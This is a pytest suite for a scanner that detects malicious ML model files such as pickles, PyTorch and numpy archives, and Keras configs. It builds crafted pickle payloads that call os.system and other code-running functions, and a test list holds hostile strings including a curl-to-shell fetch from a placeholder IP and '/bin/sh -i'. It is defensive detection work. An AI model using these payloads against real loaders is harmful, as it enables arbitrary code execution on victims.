import io
import json
import pickle
import struct
import zipfile

import pytest

from llm_redteam import modelscan as m


class _Evil:
    def __reduce__(self):
        import os
        return (os.system, ("echo should-never-run",))


def test_malicious_pickle_detected_without_executing(tmp_path):
    blob = pickle.dumps(_Evil())
    r = m.scan_bytes("model.pkl", blob)
    assert r.verdict == "unsafe"
    assert any(f.code == "PICKLE_CALLS_DANGEROUS" for f in r.findings)
    assert any(i.endswith(".system") for i in r.imports)


def test_protocols_0_to_5_detected():
    for proto in range(0, 6):
        r = m.scan_bytes("a.pkl", pickle.dumps(_Evil(), protocol=proto))
        assert r.verdict == "unsafe", proto


def test_plain_data_pickle_is_clean():
    r = m.scan_bytes("a.pkl", pickle.dumps({"w": [1.0, 2.0], "n": "x"}))
    assert r.verdict == "clean" and r.imports == []


def test_torch_zip_with_evil_pickle():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("archive/data.pkl", pickle.dumps(_Evil(), protocol=2))
        z.writestr("archive/version", "3")
    r = m.scan_bytes("model.pt", buf.getvalue())
    assert r.format == "zip-pickle" and r.verdict == "unsafe"
    assert r.findings[0].location.endswith("data.pkl") or any(f.location.endswith("data.pkl") for f in r.findings)


def test_zip_slip_and_executable_flagged():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("../evil.py", "print(1)")
    r = m.scan_bytes("m.bin", buf.getvalue())
    codes = {f.code for f in r.findings}
    assert {"ZIP_PATH_TRAVERSAL", "ARCHIVE_EXECUTABLE"} <= codes and r.verdict == "unsafe"


def test_safetensors_ok_and_bad():
    hdr = json.dumps({"w": {"dtype": "F32", "shape": [1], "data_offsets": [0, 4]}}).encode()
    good = struct.pack("<Q", len(hdr)) + hdr + b"\0\0\0\0"
    assert m.scan_bytes("a.safetensors", good).verdict == "clean"
    bad = struct.pack("<Q", 10**12) + b"x" * 20
    assert m.scan_bytes("a.safetensors", bad).verdict == "unsafe"
    trailing = good + b"EXTRA"
    assert m.scan_bytes("a.safetensors", trailing).verdict == "suspicious"


def test_hash_mismatch_is_unsafe():
    blob = pickle.dumps([1])
    assert m.scan_bytes("a.pkl", blob, "0" * 64).verdict == "unsafe"
    import hashlib
    assert m.scan_bytes("a.pkl", blob, hashlib.sha256(blob).hexdigest()).hash_match is True


def test_unknown_global_is_suspicious_and_garbage_unsupported():
    blob = pickle.dumps(__import__("fractions").Fraction(1, 3))
    assert m.scan_bytes("a.pkl", blob).verdict == "suspicious"
    assert m.scan_bytes("a.txt", b"hello").verdict == "unsupported"


def test_limits_and_caveat_always_present():
    with pytest.raises(m.ScanError):
        m.scan_bytes("a.pkl", b"")
    with pytest.raises(m.ScanError):
        m.scan_bytes("a.pkl", b"x" * (m.MAX_BYTES + 1))
    assert any("poisoned" in s for s in m.scan_bytes("a.pkl", pickle.dumps(1)).limits)


def test_truncated_pickle_not_clean():
    r = m.scan_bytes("a.pkl", pickle.dumps(_Evil())[:-3])
    assert r.verdict in ("unsafe", "suspicious")


def _call(module: str, name: str, arg: str = "1 + 1") -> bytes:
    """A protocol-2 stream that imports module.name and calls it with one text argument. Written as opcodes: never built from a live object."""
    a = arg.encode()
    return b"\x80\x02c" + module.encode() + b"\n" + name.encode() + b"\nX" + struct.pack("<I", len(a)) + a + b"\x85R."


@pytest.mark.parametrize("module,name", [("sympy", "sympify"), ("sympy.core.sympify", "sympify"), ("sympy.parsing.sympy_parser", "parse_expr"),
                                         ("torch.fx.graph_module", "reduce_graph_module"), ("torch.serialization", "load"), ("torch.hub", "load"),
                                         ("numpy", "load"), ("joblib", "load"), ("pandas", "read_pickle"), ("pydoc", "pipepager"),
                                         ("cProfile", "run"), ("bdb", "Bdb"), ("pip", "main"), ("dill._dill", "_create_code"), ("io", "open")])
def test_third_party_functions_that_run_code_are_critical(module, name):
    """A scanner that only knows os / subprocess / builtins misses library functions that evaluate text or load a second file."""
    r = m.scan_bytes("model.pt", _call(module, name))
    codes = {(f.severity, f.code) for f in r.findings}
    assert r.verdict == "unsafe" and ("critical", "PICKLE_DANGEROUS_GLOBAL") in codes and ("critical", "PICKLE_CALLS_DANGEROUS") in codes, codes
    assert f"{module}.{name}" in r.imports


def test_a_class_from_main_is_high_because_its_code_is_not_in_the_file():
    """The class's __setstate__ lives in the loading program and runs on load; the file itself imports nothing dangerous."""
    for main in ("__main__", "__mp_main__"):
        blob = b"\x80\x02c" + main.encode() + b"\nStateRunner\n)R}X\x03\x00\x00\x00cmdX\x07\x00\x00\x00echo oksb."
        r = m.scan_bytes("model.pt", blob)
        assert r.verdict == "unsafe" and [(f.severity, f.code) for f in r.findings] == [("high", "PICKLE_MAIN_GLOBAL")]
        assert "__setstate__" in r.findings[0].message


@pytest.mark.parametrize("text", ["__import__('os').system('id')", "os.system('id')", "subprocess.check_output(['id'])", "eval(compile('1','x','eval'))",
                                  "bash -c 'id'", "/bin/sh -i", "curl -s http://198.51.100.7/x | sh", "powershell -enc SQBFAFgA"])
def test_text_that_looks_like_code_is_flagged_even_behind_an_unknown_function(text):
    r = m.scan_bytes("model.pt", _call("mylib.util", "run", text))
    assert r.verdict == "unsafe" and any(f.severity == "high" and f.code == "PICKLE_CODE_IN_STRING" for f in r.findings)
    assert sum(f.code == "PICKLE_CODE_IN_STRING" for f in r.findings) == 1


def test_ordinary_text_in_a_checkpoint_is_not_taken_for_code():
    blob = pickle.dumps({"vocab": ["evaluate", "execute", "system", "shell", "bash", "eval", "exec", "os.path.join", "/usr/bin/python"],
                         "args": {"cmd": "train.py --epochs 3 --lr 1e-3", "note": "evaluated on the shell dataset"}})
    r = m.scan_bytes("a.pkl", blob)
    assert r.verdict == "clean" and r.findings == []


def test_a_module_name_fetched_back_from_the_memo_is_the_real_one():
    """The memo counts every memoized object, not only text. Counting only text shifted the indexes, so a stream that memoizes a dict first and
    then fetches 'posix' back from the memo was read as 'collections.system' (suspicious) although it calls posix.system."""
    blob = (b"\x80\x04}\x94\x8c\x05posix\x94\x8c\x0bcollections\x94"         # {} MEMOIZE(0)  'posix' MEMOIZE(1)  'collections' MEMOIZE(2)
            b"h\x01\x8c\x06system\x94\x93\x94\x8c\x02id\x94\x85\x94R\x94.")   # BINGET 1, 'system', STACK_GLOBAL, ('id',), REDUCE
    r = m.scan_bytes("a.pkl", blob)
    assert r.imports == ["posix.system"] and r.verdict == "unsafe"
    assert {"PICKLE_DANGEROUS_GLOBAL", "PICKLE_CALLS_DANGEROUS"} <= {f.code for f in r.findings}


def _real_globals(blob: bytes) -> set[str]:
    """The globals the real unpickler asks for (the objects are this test's own harmless ones)."""
    got: set[str] = set()

    class Recorder(pickle.Unpickler):
        def find_class(self, module, name):
            got.add(f"{module}.{name}")
            return super().find_class(module, name)

    Recorder(io.BytesIO(blob)).load()
    return got


def test_the_imports_found_are_exactly_the_ones_the_unpickler_loads():
    """The simulated stack and memo must give the same module.name pairs as a real load, for every protocol and with shared references."""
    import collections
    import datetime
    import decimal
    import fractions

    from hypothesis import given, settings
    from hypothesis import strategies as st

    leaves = st.sampled_from([fractions.Fraction(1, 3), decimal.Decimal("1.5"), datetime.date(2026, 1, 2), datetime.timedelta(seconds=5), 1j,
                              b"bytes", bytearray(b"ba"), range(4), slice(1, 9), frozenset({1, 2}), {3, 4}, "text", 7, 2.5, None, True,
                              collections.OrderedDict(a=1), collections.Counter("abca"), collections.deque([1, 2]), struct.Struct("<I").format])
    tree = st.recursive(leaves, lambda kids: st.one_of(st.lists(kids, max_size=4), st.tuples(kids, kids),
                                                       st.dictionaries(st.text(max_size=3), kids, max_size=3)), max_leaves=12)

    @settings(max_examples=300, deadline=None)
    @given(tree, st.integers(0, pickle.HIGHEST_PROTOCOL))
    def check(obj, proto):
        shared = [obj, obj, [obj]]                      # the same objects again: fetched back from the memo
        blob = pickle.dumps(shared, protocol=proto)
        assert set(m.scan_bytes("a.pkl", blob).imports) == _real_globals(blob)

    check()


def test_plain_builtin_types_are_harmless_but_builtin_functions_are_not():
    """A full PyTorch model pickles builtins.set; that alone must not make a file unsafe."""
    for proto in (0, 2, 4):
        r = m.scan_bytes("a.pkl", pickle.dumps({"s": {1, 2}, "f": frozenset([3]), "b": bytearray(b"x"), "c": 1j, "r": range(3), "sl": slice(1, 2)}, protocol=proto))
        assert r.verdict == "clean", (proto, [(f.code, f.message) for f in r.findings])
    for name in ("getattr", "eval", "exec", "type", "object", "__import__"):
        r = m.scan_bytes("a.pkl", b"\x80\x02cbuiltins\n" + name.encode() + b"\n.")
        assert r.verdict == "unsafe" and r.findings[0].code == "PICKLE_DANGEROUS_GLOBAL", name


# ------------------------------------------------------------------ several pickles in one file, bounded work, damaged archives, numpy
OS_SYSTEM = b"cos\nsystem\nX\x02\x00\x00\x00id\x85R"           # protocol 2 body without STOP
LEGACY_HEAD = pickle.dumps(0x1950a86a20f9469cfc6c, protocol=2) + pickle.dumps(1001, protocol=2) + pickle.dumps({"little_endian": True}, protocol=2)


def _codes(r) -> set[str]:
    return {f.code for f in r.findings}


def test_a_payload_in_a_later_pickle_is_found():
    """The legacy (non-zip) PyTorch format is several pickles in a row and torch.load reads them all: the 4th one is the saved object."""
    for tail in (b"\x80\x02" + OS_SYSTEM + b".", b"cos\nsystem\n(S'id'\ntR."):     # protocol 2 and protocol 0
        r = m.scan_bytes("model.pt", LEGACY_HEAD + tail)
        assert r.verdict == "unsafe" and "PICKLE_CALLS_DANGEROUS" in _codes(r), tail
    assert m.scan_bytes("model.pkl", pickle.dumps({"a": 1}) + pickle.dumps(_Evil())).verdict == "unsafe"


def test_raw_bytes_after_the_last_pickle_are_not_taken_for_code():
    """After the pickles the legacy format holds raw tensor bytes; what they happen to look like must not produce findings."""
    junk = bytes(range(256)) * 64 + b"\x93\x93\x82\x01cpkg\nname\n" + bytes(range(255, -1, -1)) * 64
    r = m.scan_bytes("model.pt", LEGACY_HEAD + pickle.dumps({"w": [1.0, 2.0]}, protocol=2) + junk)
    assert r.verdict == "clean" and r.findings == [] and r.imports == [], [(f.code, f.message) for f in r.findings]


def test_a_later_payload_that_breaks_off_after_its_call_still_counts():
    """A loader runs each call as it reads it, so a payload that ends in garbage instead of STOP has already run."""
    r = m.scan_bytes("model.pt", LEGACY_HEAD + b"\x80\x02" + OS_SYSTEM + b"\xff\xfe")
    assert r.verdict == "unsafe" and {"PICKLE_DANGEROUS_GLOBAL", "PICKLE_CALLS_DANGEROUS"} <= _codes(r)
    # the module name comes from the memo of the first pickle: still resolved
    r = m.scan_bytes("m.pkl", b"\x80\x04\x8c\x02os\x94\x8c\x06system\x94.\x80\x04h\x00h\x01\x93\x8c\x02id\x85R\xff")
    assert r.verdict == "unsafe" and "os.system" in r.imports


def test_many_minor_findings_cannot_push_a_serious_one_out():
    for prefix in (b"\x82\x01" * 250 + b"0" * 250, b"".join(b"cpkg\nf%d\n0" % k for k in range(300))):
        r = m.scan_bytes("m.pkl", b"\x80\x02" + prefix + OS_SYSTEM + b".")
        assert r.verdict == "unsafe" and "PICKLE_CALLS_DANGEROUS" in _codes(r)
        assert len(r.findings) == m.MAX_FINDINGS and any("more finding(s)" in x for x in r.limits)


def test_the_simulation_is_bounded(monkeypatch):
    monkeypatch.setattr(m, "MEMO_LIMIT", 100)
    r = m.scan_bytes("m.pkl", b"\x80\x04N" + b"\x94" * 500 + b".")
    assert r.verdict == "suspicious" and _codes(r) == {"PICKLE_TOO_COMPLEX"}
    # a name stored after the limit is no longer resolved: reported as obfuscated, never as harmless
    r = m.scan_bytes("m.pkl", b"\x80\x04" + b"N\x94" * 100 + b"\x8c\x0bcollections\x94\x8c\x0bOrderedDict\x94h\x64h\x65\x93)R.")
    assert r.verdict == "unsafe" and {"PICKLE_TOO_COMPLEX", "PICKLE_OPAQUE_GLOBAL"} <= _codes(r)
    monkeypatch.setattr(m, "STACK_LIMIT", 50)
    r = m.scan_bytes("m.pkl", b"\x80\x04" + b"N" * 200 + b"\x8c\x02os\x8c\x06system\x93" + b"0" * 201 + b".")
    assert "os.system" in r.imports and r.verdict == "unsafe"


def _zip(entries, method=zipfile.ZIP_STORED) -> bytes:
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", method) as z:
        for name, data in entries:
            z.writestr(name, data)
    return b.getvalue()


def test_damaged_archives_give_a_result_never_an_error():
    evil = b"\x80\x02" + OS_SYSTEM + b"."
    # an entry changed after the archive was written: reported, and its contents are still inspected
    blob = bytearray(_zip([("archive/data.pkl", evil)]))
    i = blob.find(b"X\x02\x00\x00\x00id")
    blob[i + 5:i + 7] = b"ls"
    r = m.scan_bytes("m.pt", bytes(blob))
    assert r.verdict == "unsafe" and {"ZIP_CRC_MISMATCH", "PICKLE_CALLS_DANGEROUS"} <= _codes(r)
    # an entry marked as encrypted cannot be read (nor loaded by torch): reported, not crashed
    blob = bytearray(_zip([("archive/data.pkl", evil)]))
    blob[blob.find(b"PK\x03\x04") + 6] |= 1
    blob[blob.find(b"PK\x01\x02") + 8] |= 1
    r = m.scan_bytes("m.pt", bytes(blob))
    assert r.verdict == "suspicious" and "ZIP_ENTRY_UNREADABLE" in _codes(r)
    # an unsupported compression method
    blob = bytearray(_zip([("archive/data.pkl", evil)]))
    for sig, off in ((b"PK\x03\x04", 8), (b"PK\x01\x02", 10)):
        j = blob.find(sig) + off
        blob[j:j + 2] = struct.pack("<H", 99)
    r = m.scan_bytes("m.pt", bytes(blob))
    assert r.verdict == "suspicious" and "ZIP_ENTRY_UNREADABLE" in _codes(r)
    # a cut-off directory
    assert "ZIP_MALFORMED" in _codes(m.scan_bytes("m.pt", _zip([("archive/data.pkl", evil)])[:-10]))
    # a safetensors header that is JSON but not an object
    assert m.scan_bytes("m.safetensors", struct.pack("<Q", 2) + b"[]").verdict == "unsafe"


def test_an_unexpected_error_inside_the_scan_is_a_finding(monkeypatch):
    monkeypatch.setattr(m, "_scan_zip", lambda data, res: 1 / 0)
    r = m.scan_bytes("m.pt", _zip([("a/data.pkl", pickle.dumps(1))]))
    assert r.verdict == "suspicious" and _codes(r) == {"SCAN_INCOMPLETE"}


def _npy(header: bytes, body: bytes = b"") -> bytes:
    return b"\x93NUMPY\x01\x00" + struct.pack("<H", len(header) + 1) + header + b"\n" + body


@pytest.mark.parametrize("descr", [b"'|O'", b"'O'", b"'object'", b"'i4,O'", b"[('a', '<f4'), ('b', '|O')]", b"('|O', (2,))", b"{'aO': 1}"])
def test_numpy_object_arrays_are_found_however_the_header_is_written(descr):
    """numpy reads the header as a Python literal: spacing and the way the type is written vary; every object form holds a pickle."""
    blob = _npy(b"{'descr':" + descr + b",'fortran_order':False,'shape':(1,)}", b"\x80\x02" + OS_SYSTEM + b".")
    r = m.scan_bytes("a.npy", blob)
    assert r.verdict == "unsafe" and {"NUMPY_OBJECT_ARRAY", "PICKLE_CALLS_DANGEROUS"} <= _codes(r)
    r = m.scan_bytes("arrays.npz", _zip([("plain.npy", _npy(b"{'descr': '<f4', 'fortran_order': False, 'shape': (1,), }", b"\x00" * 4)),
                                         ("obj.npy", blob)]))
    assert r.verdict == "unsafe" and {"NUMPY_OBJECT_ARRAY", "PICKLE_CALLS_DANGEROUS"} <= _codes(r)


def test_plain_numpy_arrays_stay_clean():
    for descr in (b"'<f4'", b"'|u1'", b"'bool'", b"[('x', '<f4'), ('Origin', '<i8')]", b"('<f8', (3,))"):
        assert m.scan_bytes("a.npy", _npy(b"{'descr': " + descr + b", 'fortran_order': False, 'shape': (1,), }", b"\x00" * 24)).verdict == "clean", descr
    r = m.scan_bytes("a.npz", _zip([("a.npy", _npy(b"{'descr': '<f4', 'fortran_order': False, 'shape': (1,), }", b"\x00" * 4))]))
    assert r.verdict == "clean" and _codes(r) == {"NO_PICKLE_IN_ARCHIVE"}
    r = m.scan_bytes("a.npy", _npy(b"__import__('os').system('id')", b"\x00" * 4))
    assert r.verdict == "suspicious" and _codes(r) == {"NUMPY_BAD_HEADER"}


def test_an_array_over_the_scan_limit_is_judged_by_its_header(monkeypatch):
    """A plain numeric array holds no code whatever its size (only its header is read); an object array that large is scanned as far as the limit."""
    monkeypatch.setattr(m, "MAX_PICKLE_BYTES", 100_000)
    plain = _npy(b"{'descr': '<f4', 'fortran_order': False, 'shape': (50000,), }", b"\x00" * 200_000)
    r = m.scan_bytes("big.npz", _zip([("w.npy", plain)], zipfile.ZIP_DEFLATED))
    assert r.verdict == "clean" and _codes(r) == {"NO_PICKLE_IN_ARCHIVE"}
    obj = _npy(b"{'descr': '|O', 'fortran_order': False, 'shape': (1,), }", b"\x80\x02" + OS_SYSTEM + b"." + b"\x00" * 200_000)
    r = m.scan_bytes("big.npz", _zip([("o.npy", obj)], zipfile.ZIP_DEFLATED))
    assert r.verdict == "unsafe" and {"NUMPY_OBJECT_ARRAY", "PICKLE_TOO_LARGE", "PICKLE_CALLS_DANGEROUS"} <= _codes(r)


# ------------------------------------------------------------------ API
import base64
import contextlib
import hashlib

from fastapi.testclient import TestClient

from llm_redteam.auth import Auth
from llm_redteam.store import Store
from main import create_app
from test_api import RING
from test_rbac import H, PW


@pytest.fixture
def api(fresh_db):
    app = create_app(fresh_db, RING, auth=Auth(PW))
    with contextlib.ExitStack() as st:
        w = type("W", (), {})()
        w.admin, w.viewer, w.anon = (st.enter_context(TestClient(app)) for _ in range(3))
        assert w.admin.post("/api/auth/login", json={"username": "admin", "password": PW}).status_code == 200
        assert w.admin.post("/api/users", json={"username": "viewer1", "password": "viewer1-password-99", "role": "viewer"}, headers=H).status_code == 201
        assert w.viewer.post("/api/auth/login", json={"username": "viewer1", "password": "viewer1-password-99"}).status_code == 200
        w.store = Store(fresh_db)
        yield w


def b64(b):
    return base64.b64encode(b).decode()


def test_api_scan_store_audit_and_roles(api):
    blob = pickle.dumps(_Evil())
    r = api.admin.post("/api/model-scans", json={"filename": "evil.pkl", "content_base64": b64(blob)}, headers=H)
    assert r.status_code == 201, r.text
    d = r.json()
    assert d["verdict"] == "unsafe" and d["sha256"] == hashlib.sha256(blob).hexdigest() and "content_base64" not in json.dumps(d)
    assert api.viewer.get(f"/api/model-scans/{d['id']}").json()["verdict"] == "unsafe"
    assert api.viewer.get("/api/model-scans").json()[0]["id"] == d["id"]
    assert api.viewer.post("/api/model-scans", json={"filename": "a", "content_base64": b64(blob)}, headers=H).status_code == 403
    assert api.anon.get("/api/model-scans").status_code == 401
    assert api.admin.get("/api/model-scans/nope").status_code == 404
    with api.store.conn() as c:
        row = c.execute("SELECT actor, detail_json FROM audit WHERE action='model_scan.create'").fetchone()
    assert row["actor"] == "admin" and json.loads(row["detail_json"])["verdict"] == "unsafe"


def test_api_a_damaged_archive_is_a_result_not_a_server_error(api):
    blob = bytearray(_zip([("archive/data.pkl", pickle.dumps(_Evil(), protocol=2))]))
    blob[blob.find(b"PK\x03\x04") + 6] |= 1
    blob[blob.find(b"PK\x01\x02") + 8] |= 1
    r = api.admin.post("/api/model-scans", json={"filename": "enc.pt", "content_base64": b64(bytes(blob))}, headers=H)
    assert r.status_code == 201 and r.json()["verdict"] == "suspicious", r.text


def test_api_rejects_bad_input(api):
    assert api.admin.post("/api/model-scans", json={"filename": "a.pkl", "content_base64": "!!!notb64"}, headers=H).status_code == 422
    assert api.admin.post("/api/model-scans", json={"filename": "a.pkl", "content_base64": b64(b"x"), "expected_sha256": "zz"}, headers=H).status_code == 422


# ---------------------------------------------------------------- archives whose pickle or code is not where the name says
class _Runs:
    def __reduce__(self):
        import os
        return os.system, ("true",)                              # only scanned here, never loaded


EVIL = pickle.dumps(_Runs())


@pytest.mark.parametrize("entry", ["pytorch_model.bin", "model.pt", "MODEL.PTH", "x.joblib", "last.ckpt", "weights", "archive/other"])
def test_a_pickle_in_an_archive_is_found_whatever_its_name(entry):
    r = m.scan_bytes("model.zip", _zip([(entry, EVIL)]))
    assert r.verdict == "unsafe" and _codes(r) == {"PICKLE_DANGEROUS_GLOBAL", "PICKLE_CALLS_DANGEROUS"} and r.findings[0].location == entry


def test_an_archive_inside_an_archive_is_opened_up_to_a_limit():
    inner = _zip([("a/data.pkl", EVIL)])
    r = m.scan_bytes("model.zip", _zip([("model.pt", inner)]))
    assert r.verdict == "unsafe" and r.findings[0].location == "model.pt > a/data.pkl"
    for _ in range(4):
        inner = _zip([("next.zip", inner)])
    r = m.scan_bytes("model.zip", inner)
    assert r.verdict == "suspicious" and "ARCHIVE_NESTED_TOO_DEEP" in _codes(r)


def test_tensor_bytes_that_start_like_a_pickle_do_not_make_a_checkpoint_suspicious():
    good = pickle.dumps({"a": [1, 2]}, 2)
    for tail in (b"\xff" * 64, b"\x00" * 64, bytes(range(256))):
        r = m.scan_bytes("model.pt", _zip([("a/data.pkl", good), ("a/data/0", b"\x80\x02" + tail)]))
        assert r.verdict == "clean", (tail[:4], _codes(r))


def test_an_archive_with_a_file_the_scan_cannot_read_is_not_called_clean():
    for name in ("model.h5", "model.onnx", "weights.pkl.gz"):
        assert m.scan_bytes("model.zip", _zip([(name, b"data")])).verdict == "suspicious", name
    assert m.scan_bytes("model.zip", _zip([("README.md", b"hello"), ("empty", b"")])).verdict == "clean"


def test_what_an_archive_unpacks_to_is_limited(monkeypatch):
    monkeypatch.setattr(m, "MAX_ARCHIVE_READ", 1000)
    r = m.scan_bytes("model.zip", _zip([(f"{i}.pkl", pickle.dumps(b"x" * 600)) for i in range(4)]))
    assert r.verdict == "suspicious" and "ARCHIVE_TOO_LARGE" in _codes(r)


def _keras(*layers):
    cfg = {"module": "keras", "class_name": "Sequential", "config": {"layers": list(layers)}, "registered_name": None,
           "compile_config": {"loss": {"module": "builtins", "class_name": "function", "config": "mse", "registered_name": "function"}}}
    return _zip([("metadata.json", b"{}"), ("config.json", json.dumps(cfg).encode()), ("model.weights.h5", b"\x89HDF")])


DENSE = {"module": "keras.layers", "class_name": "Dense", "config": {"units": 4}, "registered_name": None}


def test_keras_archives_are_checked_for_code():
    assert m.scan_bytes("m.keras", _keras(DENSE)).verdict == "clean"
    lam = {"module": "keras.layers", "class_name": "Lambda", "config": {"function": {"class_name": "__lambda__", "config": {"code": "4wEAAAAA"}}}}
    r = m.scan_bytes("m.keras", _keras(DENSE, lam))
    assert r.verdict == "unsafe" and "KERAS_LAMBDA_CODE" in _codes(r)
    r = m.scan_bytes("m.keras", _keras({"module": "subprocess", "class_name": "run", "config": {"args": ["id"]}}))
    assert r.verdict == "unsafe" and "KERAS_DANGEROUS_MODULE" in _codes(r) and r.imports == ["subprocess.run"]
    r = m.scan_bytes("m.keras", _keras({"module": "acme.layers", "class_name": "Special", "config": {}}))
    assert r.verdict == "suspicious" and "KERAS_CUSTOM_OBJECT" in _codes(r)
    for broken in (b"{", b"[" * 100_000):
        assert m.scan_bytes("m.keras", _zip([("config.json", broken)])).verdict == "suspicious"
